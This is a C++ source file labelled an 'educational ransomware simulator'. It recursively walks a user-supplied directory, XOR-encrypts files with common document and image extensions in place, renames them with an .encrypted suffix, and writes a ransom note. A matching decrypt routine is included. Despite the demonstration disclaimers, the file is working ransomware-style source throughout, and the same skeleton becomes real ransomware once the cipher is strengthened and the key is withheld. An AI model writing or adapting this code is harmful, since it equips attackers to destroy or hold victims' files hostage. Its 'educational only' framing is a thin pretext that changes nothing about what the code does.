#include <iostream>
#include <fstream>
#include <vector>
#include <string>
#include <filesystem>
#include <sstream>
#include <iomanip>
#include <cstdlib>
#include <ctime>
#include <algorithm>

namespace fs = std::filesystem;

// Mock encryption for demonstration (XOR with key)
class EducationalRansomwareSimulator {
private:
    std::string encryptionKey;
    std::string ransomNote;
    std::vector<std::string> targetExtensions = {".txt", ".doc", ".pdf", ".jpg", ".png"};
    
public:
    EducationalRansomwareSimulator() {
        // Generate a random key for this session
        srand(time(0));
        encryptionKey = generateKey();
        
        // Create ransom note
        ransomNote = 
            "=== EDUCATIONAL DEMONSTRATION ONLY ===\n"
            "This is a SIMULATED ransomware attack for educational purposes.\n"
            "Your files have been MOCK-encrypted with XOR cipher.\n\n"
            "Decryption Key: " + encryptionKey + "\n"
            "To decrypt: run the decrypter program with this key.\n\n"
            "=== THIS IS A LEGAL TEST ON OWNED HARDWARE ===\n"
            "If this were real ransomware, you'd need to pay for the key.\n"
            "But this is just a demonstration.\n";
    }
    
    std::string generateKey() {
        const std::string charset = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
        std::string key;
        for (int i = 0; i < 32; ++i) {
            key += charset[rand() % charset.length()];
        }
        return key;
    }
    
    // Simple XOR encryption (NOT secure, just for demo)
    void mockEncryptFile(const fs::path& filepath) {
        try {
            // Read file
            std::ifstream inputFile(filepath, std::ios::binary);
            if (!inputFile) return;
            
            std::vector<char> buffer((std::istreambuf_iterator<char>(inputFile)),
                                     std::istreambuf_iterator<char>());
            inputFile.close();
            
            if (buffer.empty()) return;
            
            // XOR "encryption" with key
            for (size_t i = 0; i < buffer.size(); ++i) {
                buffer[i] ^= encryptionKey[i % encryptionKey.length()];
            }
            
            // Write encrypted file
            std::ofstream outputFile(filepath, std::ios::binary);
            outputFile.write(buffer.data(), buffer.size());
            outputFile.close();
            
            // Add .encrypted extension
            fs::rename(filepath, filepath.string() + ".encrypted");
            
            std::cout << "[SIMULATED] Processed: " << filepath << std::endl;
            
        } catch (const std::exception& e) {
            std::cerr << "Error processing " << filepath << ": " << e.what() << std::endl;
        }
    }
    
    void mockDecryptFile(const fs::path& filepath, const std::string& key) {
        try {
            // Check if file has .encrypted extension
            std::string ext = filepath.extension().string();
            if (ext != ".encrypted") return;
            
            // Read encrypted file
            std::ifstream inputFile(filepath, std::ios::binary);
            if (!inputFile) return;
            
            std::vector<char> buffer((std::istreambuf_iterator<char>(inputFile)),
                                     std::istreambuf_iterator<char>());
            inputFile.close();
            
            // XOR decryption (same as encryption with XOR)
            for (size_t i = 0; i < buffer.size(); ++i) {
                buffer[i] ^= key[i % key.length()];
            }
            
            // Remove .encrypted extension
            std::string originalPath = filepath.string();
            originalPath = originalPath.substr(0, originalPath.length() - 10); // Remove ".encrypted"
            
            // Write decrypted file
            std::ofstream outputFile(originalPath, std::ios::binary);
            outputFile.write(buffer.data(), buffer.size());
            outputFile.close();
            
            // Delete encrypted file
            fs::remove(filepath);
            
            std::cout << "[DECRYPTED] Restored: " << originalPath << std::endl;
            
        } catch (const std::exception& e) {
            std::cerr << "Error decrypting " << filepath << ": " << e.what() << std::endl;
        }
    }
    
    void createRansomNote(const fs::path& directory) {
        std::ofstream note(directory / "READ_THIS_DEMO.txt");
        note << ransomNote;
        note.close();
    }
    
    void runSimulation(const std::string& testDirectory) {
        std::cout << "\n=== EDUCATIONAL RANSOMWARE SIMULATOR ===\n";
        std::cout << "Running in: " << testDirectory << "\n";
        std::cout << "This will only process files with extensions: ";
        for (const auto& ext : targetExtensions) std::cout << ext << " ";
        std::cout << "\n\nSimulation Key: " << encryptionKey << "\n";
        std::cout << "Keep this key for decryption!\n\n";
        
        // Create test files if directory is empty
        createTestFiles(testDirectory);
        
        // Process files
        int fileCount = 0;
        for (const auto& entry : fs::recursive_directory_iterator(testDirectory)) {
            if (entry.is_regular_file()) {
                std::string ext = entry.path().extension().string();
                if (std::find(targetExtensions.begin(), targetExtensions.end(), ext) != targetExtensions.end()) {
                    mockEncryptFile(entry.path());
                    fileCount++;
                }
            }
        }
        
        // Create ransom note
        createRansomNote(testDirectory);
        
        std::cout << "\n=== SIMULATION COMPLETE ===\n";
        std::cout << "Processed " << fileCount << " files\n";
        std::cout << "Decryption key: " << encryptionKey << "\n";
        std::cout << "Ransom note created: READ_THIS_DEMO.txt\n";
    }
    
    void runDecryption(const std::string& testDirectory, const std::string& key) {
        std::cout << "\n=== DECRYPTION SIMULATOR ===\n";
        
        int fileCount = 0;
        for (const auto& entry : fs::recursive_directory_iterator(testDirectory)) {
            if (entry.is_regular_file() && entry.path().extension().string() == ".encrypted") {
                mockDecryptFile(entry.path(), key);
                fileCount++;
            }
        }
        
        std::cout << "\nDecrypted " << fileCount << " files\n";
    }
    
private:
    void createTestFiles(const std::string& directory) {
        // Create some test files if directory looks empty
        int txtCount = 0;
        for (const auto& entry : fs::directory_iterator(directory)) {
            if (entry.is_regular_file()) {
                std::string ext = entry.path().extension().string();
                if (ext == ".txt") txtCount++;
            }
        }
        
        if (txtCount < 3) {
            std::cout << "Creating test files...\n";
            std::vector<std::string> testContents = {
                "This is a test file for educational ransomware simulation.",
                "File contents would be encrypted in a real attack.",
                "This simulation uses XOR cipher for demonstration only."
            };
            
            for (int i = 0; i < 3; ++i) {
                std::ofstream file(directory + "/test_file_" + std::to_string(i) + ".txt");
                file << testContents[i] << "\nCreated for ransomware education demo.";
                file.close();
            }
        }
    }
};

// Separate decrypter program
int main() {
    std::cout << "=== RANSOMWARE EDUCATION TOOL ===\n";
    std::cout << "1. Run simulation (mock encrypt files)\n";
    std::cout << "2. Decrypt files\n";
    std::cout << "3. Exit\n";
    std::cout << "Choice: ";
    
    int choice;
    std::cin >> choice;
    
    EducationalRansomwareSimulator simulator;
    
    if (choice == 1) {
        std::string path;
        std::cout << "Enter test directory path (use ./test_folder): ";
        std::cin >> path;
        
        // Create directory if it doesn't exist
        if (!fs::exists(path)) {
            fs::create_directory(path);
        }
        
        simulator.runSimulation(path);
        
    } else if (choice == 2) {
        std::string path, key;
        std::cout << "Enter directory to decrypt: ";
        std::cin >> path;
        std::cout << "Enter decryption key: ";
        std::cin >> key;
        
        simulator.runDecryption(path, key);
    }
    
    std::cout << "\nPress Enter to exit...";
    std::cin.ignore();
    std::cin.get();
    
    return 0;
}
